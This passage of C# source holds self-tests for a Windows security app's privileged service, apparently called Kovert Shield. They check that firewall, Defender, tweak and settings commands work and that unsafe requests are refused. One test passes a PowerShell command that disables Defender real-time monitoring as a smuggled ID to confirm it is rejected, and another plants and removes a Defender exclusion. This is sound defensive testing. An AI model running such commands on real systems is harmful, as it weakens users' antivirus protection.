            var off = await Act("webshield.off");
            var offOk = off?.Ok == true && !Guard.WebShield.IsEnabled;
            ok &= onOk && offOk;
            notes.Add($"Web Shield via service: on {(onOk ? "ok" : "FAILED " + on?.Message)}, off {(offOk ? "ok" : "FAILED " + off?.Message)}");
        }
        finally
        {
            if (hadList is not null) await File.WriteAllBytesAsync(list, hadList); else try { File.Delete(list); } catch { }
            if (wasOn) await Act("webshield.on");
        }

        // Firewall: block a program, unblock it; never Kovert Shield itself.
        var fwDir = Path.Combine(KnownLocations.Downloads, "KovertFirewallTest");
        Directory.CreateDirectory(fwDir);
        var prog = Path.Combine(fwDir, "kovertfw.exe");
        File.Copy(Path.Combine(Environment.SystemDirectory, "PING.EXE"), prog, true);
        try
        {
            var block = await Act("firewall.block", new { path = prog });
            var blocked = block?.Ok == true && AppFirewall.BlockedApps().Contains(prog);
            var unblock = await Act("firewall.unblock", new { path = prog });
            var unblocked = unblock?.Ok == true && !AppFirewall.BlockedApps().Contains(prog);
            var selfRefused = false;
            try { await Act("firewall.block", new { path = Installer.InstalledExe }); }
            catch (Core.Ipc.IpcException) { selfRefused = true; }
            ok &= blocked && unblocked && selfRefused;
            notes.Add($"firewall via service: block {(blocked ? "ok" : "FAILED " + block?.Message)}, unblock {(unblocked ? "ok" : "FAILED " + unblock?.Message)}, blocking Kovert Shield refused: {selfRefused}");
        }
        finally { try { Directory.Delete(fwDir, true); } catch { } }

        // Junk: the service measures, then cleans an old temp file of this user.
        var junk = Path.Combine(KnownLocations.Temp, "kovert-junk-selftest.tmp");
        await File.WriteAllTextAsync(junk, "old junk");
        File.SetLastWriteTime(junk, DateTime.Now.AddDays(-3));
        File.SetCreationTime(junk, DateTime.Now.AddDays(-3));
        File.SetLastAccessTime(junk, DateTime.Now.AddDays(-3));
        var sizes = await Core.Ipc.ServiceClient.CallAsync<List<Core.Service.JunkDto>>("junk.analyze", null, 300_000) ?? new();
        var tempCat = sizes.FirstOrDefault(c => c.Name == "Temporary files (you)");
        var clean = await Core.Ipc.ServiceClient.CallAsync("junk.clean", new { names = new[] { "Temporary files (you)" } }, 30 * 60_000);
        var cleaned = !File.Exists(junk);
        ok &= sizes.Count >= 5 && tempCat is { Files: > 0 } && cleaned;
        var junkWhy = "";
        if (!cleaned)
        {
            // Say which rule kept it, so a failure here can be read straight from the report.
            var junkProgs = JunkSafety.RunningPrograms();
            var beside = junkProgs.Where(rp => rp.ExecutablePath is { } rpExe && string.Equals(Path.GetDirectoryName(rpExe)?.TrimEnd('\\'), KnownLocations.Temp.TrimEnd('\\'), StringComparison.OrdinalIgnoreCase))
                .Select(rp => Path.GetFileName(rp.ExecutablePath)).Distinct().Take(5);
            junkWhy = $" [program running from Temp: {JunkSafety.ProgramRunsDirectlyFrom(KnownLocations.Temp, junkProgs)} ({string.Join(", ", beside)}); " +
                  $"named by a program: {JunkSafety.UsedByProgram(junk, junkProgs)}; free to delete: {SecureFile.CanOpenForDelete(junk, false)}; " +
                  $"temp: {KnownLocations.Temp}]";
        }
        notes.Add($"junk via service: {sizes.Count} categories measured, your temp files {tempCat?.Files} file(s); old test file cleaned: {cleaned}{junkWhy} ({clean})");
        try { File.Delete(junk); } catch { }

        // A machine-wide tweak applied and reverted by the service.
        var hw = await Tuning.HardwareProfile.DetectAsync();
        var tweak = Tuning.Tweaks.TweakCatalog.CreateAll().FirstOrDefault(t => t.SystemWide && t is Tuning.RegistryTweak && t.AppliesTo(hw) && !Tuning.TweakStore.Has(t.Id));
        if (tweak is not null)
        {
            await tweak.RefreshAsync(hw);
            var before = tweak.Current;
            var ap = await Act("tweak.apply", new { id = tweak.Id });
            await tweak.RefreshAsync(hw);
            var applied = ap?.Ok == true && tweak.State == Tuning.TweakState.Applied;
            var rv = await Act("tweak.revert", new { id = tweak.Id });
            await tweak.RefreshAsync(hw);
            var reverted = rv?.Ok == true && tweak.Current == before;
            var userRefused = false;
            try { await Act("tweak.apply", new { id = "mouse-accel-off" }); }
            catch (Core.Ipc.IpcException) { userRefused = true; }
            ok &= applied && reverted && userRefused;
            notes.Add($"tweak \"{tweak.Name}\" via service: applied {applied}, reverted to \"{before}\" {reverted}; per-user tweak refused by the service: {userRefused}");
        }
        else notes.Add("tweak via service: no machine-wide tweak available on this PC (skipped)");

        // Defender switch through the service: PUA protection on, back to how it was (off needs admin: this copy is elevated).
        var prefs0 = await Defender.GetPrefsAsync();
        var puaWasOn = prefs0.PuaProtection == 1;
        var dOn = await Act("defender.on", new { id = "pua" });
        var puaOn = (await Defender.GetPrefsAsync()).PuaProtection == 1;
        if (!puaWasOn) await Act("defender.off", new { id = "pua" });
        var unknownRefused = false;
        try { await Act("defender.on", new { id = "Set-MpPreference -DisableRealtimeMonitoring $true" }); }
        catch (Core.Ipc.IpcException) { unknownRefused = true; }
        ok &= dOn?.Ok == true && puaOn && unknownRefused;
        notes.Add($"Defender switch via service: PUA on {(puaOn ? "ok" : "FAILED " + dOn?.Message)}, restored to {(puaWasOn ? "on" : "off")}; a script instead of an ID refused: {unknownRefused}");

        // A planted exclusion removed through the service (looked up again by the service).
        var exPath = @"C:\KovertExclusionTest";
        await PowerShell.RunAsync($"Add-MpPreference -ExclusionPath {PowerShell.Q(exPath)}", TimeSpan.FromSeconds(60));
        var exRemoved = await Act("defender.exclusion.remove", new { kind = "Path", value = exPath });
        var exGone = !(await Defender.GetPrefsAsync()).ExclusionPath.Contains(exPath, StringComparer.OrdinalIgnoreCase);
        var fakeRefused = (await Act("defender.exclusion.remove", new { kind = "Path", value = @"C:\NotAnExclusion" }))?.Ok == false;
        ok &= exRemoved?.Ok == true && exGone && fakeRefused;
        notes.Add($"exclusion removal via service: {(exGone ? "removed" : "FAILED " + exRemoved?.Message)}; one that isn't set refused: {fakeRefused}");

        // App removal, running as the user: the service backs an app up from its own list (no uninstall here).
        var apps = await InstalledApps.ListAsync();
        var app = apps.FirstOrDefault(a => a.Kind == Tuning.BloatKind.Program && string.IsNullOrWhiteSpace(a.InstallLocation) && !a.Name.Contains("Kovert"));
        if (app is not null)
        {
            var before = RecoveryVault.List().Select(v => v.Id).ToHashSet();
            var bk = await Act("apps.backup", new { kind = app.Kind.ToString(), identity = app.Identity });
            var added = RecoveryVault.List().FirstOrDefault(v => !before.Contains(v.Id));
            var bogusRefused = false;
            try { await Act("apps.backup", new { kind = "Program", identity = "not-an-installed-app" }); }
            catch (Core.Ipc.IpcException) { bogusRefused = true; }
            ok &= bk?.Ok == true && added is not null && bogusRefused;
            notes.Add($"app backup via service ({app.Name}): {(added is not null ? "in the vault" : "FAILED " + bk?.Message)}; an app that isn't installed refused: {bogusRefused}");
            if (added is not null) await Act("vault.delete", new { id = added.Id });
        }
        else notes.Add("app backup via service: no small program on this PC (skipped)");

        // Updates: the command answers (this build is newer than the live release, so nothing to install).
        var up = await Core.Ipc.ServiceClient.CallAsync("update.install", null, 300_000);
        var upMsg = up?.GetProperty("message").GetString() ?? "";
        var upOk = up?.GetProperty("ok").GetBoolean() == true && up?.TryGetProperty("restarting", out _) != true;
        ok &= upOk;
        notes.Add($"update via service: {upMsg}");
        return (ok, string.Join("; ", notes));
    }

    /// <summary>
    /// Stage 2.5, run by the installed copy started with a basic-user token: what the app can and can't do without
    /// administrator rights while the Kovert Service is running.
    /// </summary>
    public static async Task<int> UserModeChildToFileAsync(string outFile)
    {
        var notes = new List<string>();
        var ok = true;
        void Check(bool pass, string text) { ok &= pass; notes.Add((pass ? "" : "FAILED: ") + text); }
        try
        {
            Check(!AppInfo.IsAdmin, $"running without administrator rights: {!AppInfo.IsAdmin}");
            Check(Installer.IsInstalledCopy, $"installed copy: {Installer.IsInstalledCopy}");
            var available = await Core.Ipc.ServiceClient.IsAvailableAsync(5000);
            if (!available)
            {
                string why;
                try { await Core.Ipc.ServiceClient.CallDirectAsync("ping", null, 5000); why = "ping answered on retry"; }
                catch (Exception ex) { why = ex.GetType().Name + ": " + ex.Message; }
                Check(false, "service reachable: False (" + why + ")");
            }
            else
            {
                Check(true, "service reachable: True");
                var status = await Core.Ipc.ServiceClient.CallDirectAsync("status");
                Check(status?.GetProperty("guardRunning").ValueKind is JsonValueKind.True or JsonValueKind.False, "status (read): ok");
                var reload = await Core.Ipc.ServiceClient.CallDirectAsync("guard.reload");
                Check(reload is not null, "guard.reload (change, installed copy): allowed");
                var vault = await Core.Ipc.ServiceClient.CallDirectAsync("vault.list");
                Check(vault?.ValueKind == JsonValueKind.Array, $"vault list through the service: {vault?.GetArrayLength()} entries");
                var history = await Core.Ipc.ServiceClient.CallDirectAsync("network.history");
                var metrics = await Core.Ipc.ServiceClient.CallDirectAsync("guard.metrics");
                Check(history?.ValueKind == JsonValueKind.Array && metrics?.TryGetProperty("queueLimit", out _) == true,
                    $"network history ({history?.GetArrayLength()} rows) and Guard metrics through the service: {metrics}");
                var snap = await Reporting.HistorySource.LoadAsync(DateTime.UtcNow.AddDays(-1));
                var incidents = Reporting.IncidentBuilder.Build(snap.Detections, snap.Vault, snap.Network, snap.Audit);
                var report = Reporting.ReportWriter.Html(Reporting.HistorySource.Report(snap, DateTime.UtcNow.AddDays(-1), "user-mode self-test"));
                Check(snap.Problems.Count == 0 && snap.Detections.Count > 0 && snap.Audit.Count > 0 && report.Length > 0,
                    $"History page as the user: {snap.Detections.Count} detections, {snap.Audit.Count} audit entries, {incidents.Count} incidents, report {report.Length / 1024} KB" +
                    (snap.Problems.Count > 0 ? " — problems: " + string.Join("; ", snap.Problems) : ""));

                var purgeRefused = false;
                try { await Core.Ipc.ServiceClient.CallDirectAsync("vault.purge", new { days = 3650 }); }
                catch (Core.Ipc.IpcException ex) { purgeRefused = ex.Message == Core.Ipc.IpcServer.NeedsAdmin; }
                Check(purgeRefused, $"protection-lowering command (vault.purge) refused without administrator: {purgeRefused}");

                var current = Tuning.AppSettings.Load();
                Check(true, $"settings readable: GuardOn={current.GuardOn}");
                var changed = current.Clone();
                changed.VaultRetentionDays = current.VaultRetentionDays == 29 ? 31 : 29;
                await Core.Ipc.ServiceClient.CallDirectAsync("settings.set", new { settings = changed });
                var saved = Tuning.AppSettings.Load();
                Check(saved.VaultRetentionDays == changed.VaultRetentionDays && saved.GuardOn == current.GuardOn && saved.OnboardingDone == current.OnboardingDone,
                    $"a harmless change saved through the service (retention {saved.VaultRetentionDays} days, other settings kept)");
                await Core.Ipc.ServiceClient.CallDirectAsync("settings.set", new { settings = current });
                var off = current.Clone();
                off.GuardOn = false;
                var offRefused = false;
                try { await Core.Ipc.ServiceClient.CallDirectAsync("settings.set", new { settings = off }); }
                catch (Core.Ipc.IpcException ex) { offRefused = ex.Message == Core.Ipc.IpcServer.NeedsAdmin; }
                Check(offRefused && Tuning.AppSettings.Load().GuardOn == current.GuardOn, $"switching Kovert Guard off refused without administrator: {offRefused}");
            }

            if (available)
            {
                var defOffRefused = false;
                try { await Core.Ipc.ServiceClient.CallDirectAsync("defender.off", new { id = "realtime" }); }
                catch (Core.Ipc.IpcException ex) { defOffRefused = ex.Message == Core.Ipc.IpcServer.NeedsAdmin; }
                Check(defOffRefused, $"turning a Defender protection off refused without administrator: {defOffRefused}");
            }

            // A session tweak as the user: applied and reverted without administrator, undo data in the user's folder.
            var hw = await Tuning.HardwareProfile.DetectAsync();
            var mouse = Tuning.Tweaks.TweakCatalog.CreateAll().First(t => t.Id == "mouse-accel-off");
            await mouse.RefreshAsync(hw);
            var mouseBefore = mouse.Current;
            var ap = await mouse.ApplyAsync(hw);
            var userStore = Path.Combine(AppPaths.UserState, "tweaks.json");
            var stored = File.Exists(userStore) && (await File.ReadAllTextAsync(userStore)).Contains("mouse-accel-off");
            var rv = await mouse.RevertAsync(hw);
            await mouse.RefreshAsync(hw);
            Check(ap.Success && stored && rv.Success && mouse.Current == mouseBefore,
                $"session tweak as the user: applied {ap.Success} ({ap.Message}), undo data in the user's folder {stored}, reverted to \"{mouseBefore}\" {rv.Success && mouse.Current == mouseBefore}");

            // A duplicate goes to the Recycle Bin.
            var dupDir = Path.Combine(KnownLocations.Temp, "KovertDupTest");
            Directory.CreateDirectory(dupDir);
            var dupB = Path.Combine(dupDir, "copy (2).txt");
            await File.WriteAllTextAsync(Path.Combine(dupDir, "copy.txt"), "same");
            await File.WriteAllTextAsync(dupB, "same");
            var rec = await DuplicateFinder.RecycleAsync(new[] { new DuplicateFile { Path = dupB } });
            Check(rec.Success && !File.Exists(dupB), $"duplicate to the Recycle Bin: {rec.Message}");
            try { Directory.Delete(dupDir, true); } catch { }

            Log.Info("user-mode self-test log line");
            var userLog = AppPaths.LogFile;
            Check(userLog.StartsWith(AppPaths.UserData, StringComparison.OrdinalIgnoreCase) && File.Exists(userLog), $"own log file: {userLog}");
            var vaultLocked = false;
            try { _ = Directory.GetFiles(AppPaths.Vault).Length; }
            catch (UnauthorizedAccessException) { vaultLocked = true; }
            Check(vaultLocked, $"Recovery Vault folder unreadable to the user: {vaultLocked}");
        }
        catch (Exception ex) { Check(false, "error: " + ex.Message); }
        await File.WriteAllTextAsync(outFile, JsonSerializer.Serialize(new { ok, text = string.Join("; ", notes) }));
        return ok ? 0 : 1;
    }

    /// <summary>Entry point for <c>--service-selftest &lt;file&gt;</c>.</summary>
    public static async Task<int> ServiceChildToFileAsync(string outFile)
    {
        (bool Ok, string Text) r;
        try
        {
            var scan = await ServiceRoundTripAsync();
            var acts = await ServiceActionsRoundTripAsync();
            r = (scan.Ok && acts.Ok, scan.Text + "; " + acts.Text);
        }
        catch (Exception ex) { r = (false, "error: " + ex.Message); }
        await File.WriteAllTextAsync(outFile, JsonSerializer.Serialize(new { ok = r.Ok, text = r.Text }));
        return r.Ok ? 0 : 1;
    }
}
